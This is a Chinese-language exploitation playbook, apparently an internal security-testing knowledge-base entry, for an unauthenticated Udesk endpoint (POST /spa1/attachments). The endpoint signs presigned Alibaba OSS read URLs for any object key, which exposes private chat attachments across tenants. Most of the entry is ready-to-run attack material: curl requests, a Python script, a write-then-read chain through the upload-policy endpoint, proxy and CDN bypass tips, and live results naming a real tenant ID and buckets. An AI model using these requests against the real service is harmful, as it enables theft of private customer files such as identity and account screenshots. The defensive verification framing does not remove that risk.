# Udesk 白标租户 /spa1/attachments 零凭据签发任意 OSS 对象预签名读 URL（跨用户/跨租户文件读取签名 oracle）

> 同族姊妹条目（**写侧**）：`udesk-white-label-file-upload-policy-oss-postobject-anon-wri`
> （`GET /spa1/file_upload_policy` → PostObject 写授权）。本条讲的是**读侧**：`POST /spa1/attachments`。
> 两个接口互相独立，命中任一个不代表另一个存在，需分别验证。
>
> 本条目已合并两个集群的实测：udeskglobal.com **s9**（海外域，JSON 体）与 udesk.cn **s2**（中国域，
> JSON / form 体均可，src 走 kefutoutiao.com CNAME）。差异见第八节。

## 一、原理

Udesk 白标客服（多租户，租户号即域名首段）访客端 SPA 在展示/登记聊天附件时会调用：

```
POST /spa1/attachments
```

该接口**不校验任何身份**（无 Cookie / Token / Authorization / Origin / 特殊 UA），并且把请求体里
**客户端自选**的字段原样拿去做签名：

| 字段 | 作用 |
|---|---|
| `attachment.qiniu_key` | OSS 对象键（**调用者完全可控，不校验前缀/归属/存在性**） |
| `attachment.bucket` | 目标桶名（调用者可控） |
| `attachment.storage_policy` | `ali` = 用阿里云 OSS 签名 |
| `attachment.file_file_name` / `file_content_type` / `file_file_size` | 仅写入 DB 记录元数据 |

返回：

```json
{"code":1000,
 "attachment_id":<自增>,
 "attachment_mark":"<uuid>",
 "src":"https://<bucket>.oss-<region>.aliyuncs.com/<qiniu_key>?OSSAccessKeyId=<租户AKID>&Expires=<unix+8h>&Signature=<sig>"}
```

`src` 是用**租户自己的阿里云 AccessKeyId** 签出的预签名 GET URL，约 8 小时有效。
注意中国域 s2 集群的 src 域名是桶的 CNAME（`s2-cs-pub-std.kefutoutiao.com`），不是 `*.aliyuncs.com`，
但 query 仍是同一组 OSS 签名参数。

### 为什么这是漏洞

1. 签名点是匿名可达的 → 任何人都是该租户 OSS 账号的「**读签名 oracle**」。
2. `qiniu_key` 前缀不做任何归属校验 —— 对 `chat_upload/tid1/...`（他人 / 他租户目录、甚至不存在的 key）
   同样签出**真签名**：GET 拿到的错误是 `NoSuchKey`（签名有效、对象不存在），而不是
   `SignatureDoesNotMatch`（签名无效）。这条判据是整套结论的核心。
3. 只要知道任一对象 key（聊天附件链接、工单/邮件正文里的 `chat_upload/tid<N>/...`、前端上传接口返回的 key），
   即可跨用户、跨租户读取**私有桶**里的对象。而桶本身并不公开读（见阴性对照）。
4. 副作用：每次调用都匿名写入一条 `attachment` DB 记录（`attachment_id` 自增），可无限次匿名制造脏数据 /
   放大存储与索引。

与写侧条目（`/spa1/file_upload_policy`）的关系：写侧策略把 `key` 钉死为 `chat_upload/tid<本租户>/...`，
而本接口的 `key` **完全自由且不校验前缀** —— 这正是「读」能越权的根因。
反过来，写侧可用来**凭空造一个自证对象**，本侧再对它签名读回，形成不依赖目标存量数据的完整闭环。

## 二、前置条件

1. 租户客服域可达，**先判型**：
   - 中国域：`https://<tenant>.s2.udesk.cn`（或其它部署号）
   - 海外带部署号：`https://<tenant>.s<N>.udeskglobal.com`（本例 `s9`）
   - 海外裸租户域：`https://<tenant>.udeskglobal.com`
   - 判错回显：`{"code":2002,"code_message":"子域名无效"}` 或 404/302。
   - 基线旁证：`GET https://<tenant>.<域>/im_client/chat.html` → 200，内联加载
     `static-ud.<域>/im_client/overseas.*.js`。
2. **需要一个目标对象 key**。本漏洞不改写对象，只签 URL，所以价值取决于能否拿到 key。来源：
   聊天附件链接、工单/邮件中的附件 URL、`file_upload_policy` 返回的 `key`、前端 JS 里的路径规律。
   没 key 时可用写侧自造一个标记对象做闭环（见第三节 6）。
3. 公网直连：`curl --noproxy '*'`，Python 用 `requests` 并设 `trust_env = False`。
   该族主机经平台 mitm 代理时经常返回**假 200 / 代理页**，是本题最常见的假阳性/假阴性来源。
   若必须经前置 CDN/WAF IP 访问，记得用 `-H 'Host: <tenant>.s<N>.<域>'` 指定后端主机名。
4. 频控：约 `400r/m(tenant)`（响应头 `X-Udesk-RateLimit-Url`），取证阶段只发几发。
5. 边界：不要批量枚举 key（OSS 403/404 也可被审计），只对已有证据的少量 key 验证。
   `chat_upload/tid<N>/<name>_<sec>_<ms>_<6hex>.<ext>` 的随机部分只有 24bit，理论上可撞但极易触发
   频控/审计，不作为默认路线。

## 三、复现步骤

### 0) 零凭据基线

```bash
H='https://<tenant>.s9.udeskglobal.com'          # 中国域换成 https://<tenant>.s2.udesk.cn
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' "$H/im_client/chat.html"   # 期望 200
```

全程**不带** Cookie / Authorization / Origin / Referer。

### 1) 对任意 key 索要预签名 URL（JSON 体）

```bash
curl -sS --noproxy '*' -D - -A "$UA" \
  -X POST "$H/spa1/attachments" \
  -H 'Content-Type: application/json' \
  -d '{"attachment":{"qiniu_key":"chat_upload/tid1/zzq-probe-nonexist-9182.txt","file_file_name":"a.txt","bucket":"<bucket>","storage_policy":"ali"}}' \
  | tee sign1.json
```

期望 `200`：

```json
{"code":1000,"attachment_id":<自增>,"attachment_mark":"664c74d5-…",
 "src":"https://<bucket>.oss-eu-central-1.aliyuncs.com/chat_upload/tid1/zzq-probe-nonexist-9182.txt?OSSAccessKeyId=<REDACTED>&Expires=<unix>&Signature=pDitGZpvAWASR4PRHQPhui6DQEA%3D"}
```

### 1b) form 体（中国域 s2 实测同样可用）

```bash
curl -sS --noproxy '*' -D - \
  -X POST "$H/spa1/attachments?web_plugin_id=<id>" \
  -H "Host: <tenant>.s2.udesk.cn" \
  -H 'automation: none' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'attachment[qiniu_key]=chat_upload/tid1/zzq-nokey.png&attachment[file_file_name]=other.png&attachment[file_content_type]=image/png&attachment[file_file_size]=70&attachment[bucket]=s2-cs-pub-std&attachment[storage_policy]=ali' \
  | tee sign1b.json
```

### 2) 判据 A：签名对任意前缀真实有效

```bash
curl -sS --noproxy '*' "$(jq -r .src sign1.json)"        # 用上面返回的 src
```

- 期望 `404` `<Code>NoSuchKey</Code>` ← **这就是「oracle 成立」的证据**（签名有效，只是对象不存在）。
- 若回 `403 SignatureDoesNotMatch` → 签名对该 key 无效（前缀被限制，或 URL 被重编码）。

### 3) 判据 B：对真实存在的对象端到端读回

```bash
curl -sS --noproxy '*' -X POST "$H/spa1/attachments" -H 'Content-Type: application/json' \
  -d '{"attachment":{"qiniu_key":"chat_upload/tid<N>/<真实对象key>","file_file_name":"a.txt","file_content_type":"text/plain","file_file_size":83,"bucket":"<bucket>","storage_policy":"ali"}}' \
  | tee sign2.json
curl -sS --noproxy '*' -o got.bin "$(jq -r .src sign2.json)"
wc -c got.bin && sha256sum got.bin      # 与已知对象逐字节一致 ⇒ 读越权闭环
```

### 4) 判据 C：阴性对照（必做，排除「桶本来就公开」）

```bash
# a) 去掉签名参数
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' 'https://<bucket>/<key>'
#   期望 403 <Code>AccessDenied</Code> You do not have read permission on this object.
# b) 篡改签名
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://<bucket>/<key>?OSSAccessKeyId=<AKID>&Expires=<unix>&Signature=AAAA…%3D'
#   期望 403 <Code>SignatureDoesNotMatch</Code>
```

两条都成立 ⇒ 可读性**完全来自该签名**，而非桶公开读。

### 5) 批量脚本（python，含三组对照）

```python
#!/usr/bin/env python3
# python3 attachments_signoracle.py https://<tenant>.s9.udeskglobal.com chat_upload/tid1/x.txt [bucket]
import sys, json, hashlib, requests

BASE, KEY = sys.argv[1], sys.argv[2]
BUCKET = sys.argv[3] if len(sys.argv) > 3 else None

s = requests.Session()
s.trust_env = False                      # 关键：绕开系统代理/TUN，否则拿到假 200
s.headers.update({
    'Content-Type': 'application/json',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                  '(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
})

body = {'attachment': {'qiniu_key': KEY, 'file_file_name': 'a.txt',
                       'file_content_type': 'text/plain', 'storage_policy': 'ali'}}
if BUCKET:
    body['attachment']['bucket'] = BUCKET

r = s.post(BASE + '/spa1/attachments', json=body, timeout=20)
j = r.json()
print('POST', r.status_code, json.dumps(j, ensure_ascii=False))
src = j.get('src')
if not src:
    sys.exit('no src (缺 bucket/storage_policy? 宿主形态错?)')

g = s.get(src, timeout=30)               # 原样使用，切勿重编码 Signature
print('GET src', g.status_code, len(g.content), hashlib.sha256(g.content).hexdigest())
print('oss code:', g.text[:200] if g.status_code >= 400 else '(object body)')

# 阴性对照：去签名 / 篡改签名
bare = src.split('?')[0]
print('bare  ', s.get(bare, timeout=20).status_code)                       # 期望 403
print('forged', s.get(src.split('&Signature=')[0] + '&Signature=AAAA%3D',
                      timeout=20).status_code)                             # 期望 403
```

用法：

```bash
python3 attachments_signoracle.py 'https://<tenant>.s9.udeskglobal.com' \
        'chat_upload/tid1/zzq-probe-nonexist-9182.txt' '<bucket>'
```

输出判据组合：

| 输出 | 结论 |
|---|---|
| `POST 200` + `code=1000` + 有 `src`，`GET src 404 NoSuchKey` | 签名 oracle 成立（任意前缀可签） |
| `GET src 200` + sha256 与已知对象一致 | 端到端读越权成立 |
| `bare 403` + `forged 403` | 阴性对照通过（桶非公开读） |
| `GET src 403 SignatureDoesNotMatch` | 签名对该 key 无效：前缀被限制，或 URL 被重编码 |
| `POST 200` 但 `src:null` | 漏 `bucket` 或 `storage_policy` 不为 `ali` |
| 返回 HTML/SPA 外壳 | 宿主形态或路径写错（裸域 vs `.s<N>.`），或走了代理 |

### 6) 写→读自证闭环（无目标存量数据时，s2 实测）

```bash
# 6.1 匿名取 PostObject 写策略（private ACL）
curl -sS --noproxy '*' "https://<tenant>.s2.udesk.cn/spa1/file_upload_policy?marking=client.chat_upload&key=probe.png" | tee pol.json
# 200 {accessid,bucket,dir:"chat_upload/tid<N>/",x-oss-object-acl:"private",policy,signature,key,signed_url}

# 6.2 按策略 multipart 直传（参数名以响应为准，通常 host + key/policy/OSSAccessKeyId/Signature）
#     期望 HTTP 204 No Content

# 6.3 用返回的 key 调 /spa1/attachments 取 src，再 GET 读回，sha256 应与本地 probe.png 一致
```

这一步能同时证明：私有对象写入可控、签名 URL 是该私有对象的有效读凭据，且不依赖目标已有附件。

## 四、判据表（单页速查）

| 现象 | 含义 |
|---|---|
| 零凭据 `POST /spa1/attachments` → `200` + `code=1000` + `src` | 匿名签发成立 |
| `src` 含 `OSSAccessKeyId` / `Expires` / `Signature` | 用的是租户 AK 的预签名 GET（8h） |
| 换 `qiniu_key` 到 `chat_upload/tid1/...`（他人目录/不存在）仍出 `src` | **不校验前缀/归属/存在性 → 跨租户可签** |
| GET 该 src → `404 NoSuchKey` | 签名**真实有效**；key 存不存在是另一回事 |
| GET 该 src → `200` + sha256 一致 | 读越权闭环 |
| 去签名 / 篡改 Signature → `403 AccessDenied` / `403 SignatureDoesNotMatch` | 桶非公开读，可读性来自签名 |
| 每次调用 `attachment_id` 递增 | 匿名写 DB 记录（副作用） |
| `key` 含 `../` → `SignatureDoesNotMatch` | 路径穿越不可用（OSS 归一化不一致） |
| 不带 `bucket` → `src:null` | 必填字段缺失 |
| `{"code":2002,"code_message":"子域名无效"}` | 租户主机形态猜错 |
| 返回代理页 / 假 200 | 没 `--noproxy '*'` / 没 `trust_env=False` |
| `src` 域名是 `*.kefutoutiao.com` 而非 `*.aliyuncs.com` | 中国域 s2 的桶 CNAME，签名参数语义不变 |

## 五、影响与边界

- **读**：持有一个租户 OSS 账号的读签名能力。知道 key 即可跨用户、跨租户读取私有桶对象
  （聊天附件、工单/邮件附件等），绕过业务侧的文件归属校验。客服会话附件常含证件/账户截图。
- `qiniu_key` 与 `bucket` 都由调用者控制 ⇒ 影响面延伸到该 AK 能读到的其它桶（换桶需同时用对应 region 端点）。
  跨桶结论需单独证明，不要仅凭"签出了 URL"就下结论（签名有效 ≠ 有权限，看 GET 的错误码）。
- **写副作用**：无限次匿名创建 `attachment` 记录（`attachment_id` 自增可观测），可做脏数据/资源消耗；
  也可用来批量生成大量 8h 有效的外链。
- 不涉及服务端解析或代码执行；影响面是对象存储静态内容的**机密性**。
- 与写侧 `/spa1/file_upload_policy` 组合时：先用写侧写入自证对象拿 `key`，再用本侧对它签名读回 —— 但组合
  不是必须的，只要能从业务侧获得任一 key，单靠本接口就能越权读。
- s2/中国域本次评估为 medium：需要先获得 key（随机部分 24bit），影响限于对象机密性；同一原语在 s9 记 high。

## 六、失败时的常见原因

- **`GET src` 403 SignatureDoesNotMatch**：URL 被二次编码（`%2B`→`%252B`、`%3D`→`%253D`）或被日志/终端截断；
  `Signature` 必须**原样**放入 URL，不要 `urlencode` 整个 `src`，也不要用 shell 里未加引号的变量。
- **拿到 SPA 的 HTML/`text/html`**：路径少了 `/spa1` 前缀、宿主形态写错（裸域 vs `.s<N>.`、udesk.cn vs
  udeskglobal.com）、或请求被边缘改写。
- **HTTP 200 但内容是代理/防火墙页**：没 `--noproxy '*'`（requests 没设 `trust_env=False`）。
- **`src:null` 或 `code` 非 1000**：漏 `bucket`、`storage_policy` 不是 `ali`、或该租户未启用阿里云存储。
- **`404 NoSuchKey`** 不是失败，是 oracle 成立的正向判据；要闭环再找一个**真实存在**的 key（或用第三节 6 自造）。
- **经 CDN/WAF 前置 IP 直连时 404/400**：补 `-H 'Host: <tenant>.s<N>.<域>'`。
- **频率限制**：单租户约 400 r/m，批量验证会被限速（响应头会带 `X-Udesk-RateLimit-*`）。

## 七、实测参数（复核用，已脱敏）

### 7.1 udeskglobal.com s9（task#20 / finding 303）

- 入口：`https://<tenant>.s9.udeskglobal.com/spa1/attachments`
- 桶 / 端点：`s9-cs-pub` @ `oss-eu-central-1`
- AccessKeyId：`<REDACTED>`（同一租户每次签发返回同一枚 AKID，复测以实时响应为准；**不要**把 AKID 原值写入报告或日志）
- 有效时长：`Expires` 约 +8 小时
- 真实对象读回：83 B，`sha256=a177db921347e09dc40724878b3c4073dae95be04cdd13c6a6bec30a1b6b63a1`（与桶内既有对象逐字节一致）
- 任意前缀签发：`chat_upload/tid1/zzq-probe-nonexist-9182.txt` → 200 + `src`，GET → `404 NoSuchKey`
- 阴性对照：去签名裸 GET → `403 AccessDenied`「You do not have read permission on this object.」；
  Signature 改成 `AAAA…=` → `403 SignatureDoesNotMatch`
- 副作用：零凭据一次会话内新建 6 条 `attachment` 记录（`attachment_id` 13015704…13015712）

### 7.2 udesk.cn s2 中国域（task#10 / finding 380，租户 1359545）

- 入口：`https://1359545.s2.udesk.cn/spa1/attachments`（yubit 站点客服组件 iframe 的后端）
- 桶 / 端点：`s2-cs-pub-std`，src 域名 CNAME `s2-cs-pub-std.kefutoutiao.com`
- AccessKeyId：`<REDACTED>`（每次签发同一枚，勿原值外泄）
- 匿名取写策略：`GET /spa1/file_upload_policy?marking=client.chat_upload&key=zzq8792a.png` →
  200，`x-oss-object-acl=private`，`dir=chat_upload/tid32970/`
- 匿名直传：按策略 multipart POST → `204 No Content`
- 签名读回：对自建 key 签名 → GET 200，`70 B` 1x1 PNG，
  `sha256=497790947d4666760ce38f3c00e852c71fdb66cae849bae8e9ede352719e1581` 与本地一致
- 跨租户盲签：`qiniu_key=chat_upload/tid1/zzq8792nokey.png`（不存在、非本 tid）→ 200
  `{"code":1000,"attachment_id":13898533,"src":"https://s2-cs-pub-std.kefutoutiao.com/chat_upload/tid1/zzq8792nokey.png?OSSAccessKeyId=<REDACTED>&Expires=<unix>&Signature=TWUw%2B…%3D"}`
- 阴性对照：私有对象裸 URL GET → `403 AccessDenied`「You do not have read permission on this object.」
- key 形态：`chat_upload/tid<N>/<文件名>_<秒>_<毫秒>_<6hex>.<ext>`
- 未闭环面（非阴性）：`getMediaUrl` 的 `media_id` 仅来自微信小程序 serverId，无法自造样本，归属判据本轮不可达。

## 八、写回说明

- 本条为同一原语的**合并条目**：s9 与 s2 共用 `POST /spa1/attachments` 零鉴权签名逻辑，差异仅在域形态、
  桶名/端点、请求体编码；判据、阴性对照、失败原因完全一致。
- 新增 s2 的增量价值：① 证明 udesk.cn 中国域同样存在（不是仅海外域）；② 证明 form-urlencoded
  与 JSON 两种体都接受；③ 提供「写策略→直传→签名→读回」的自证闭环，不依赖目标存量 key。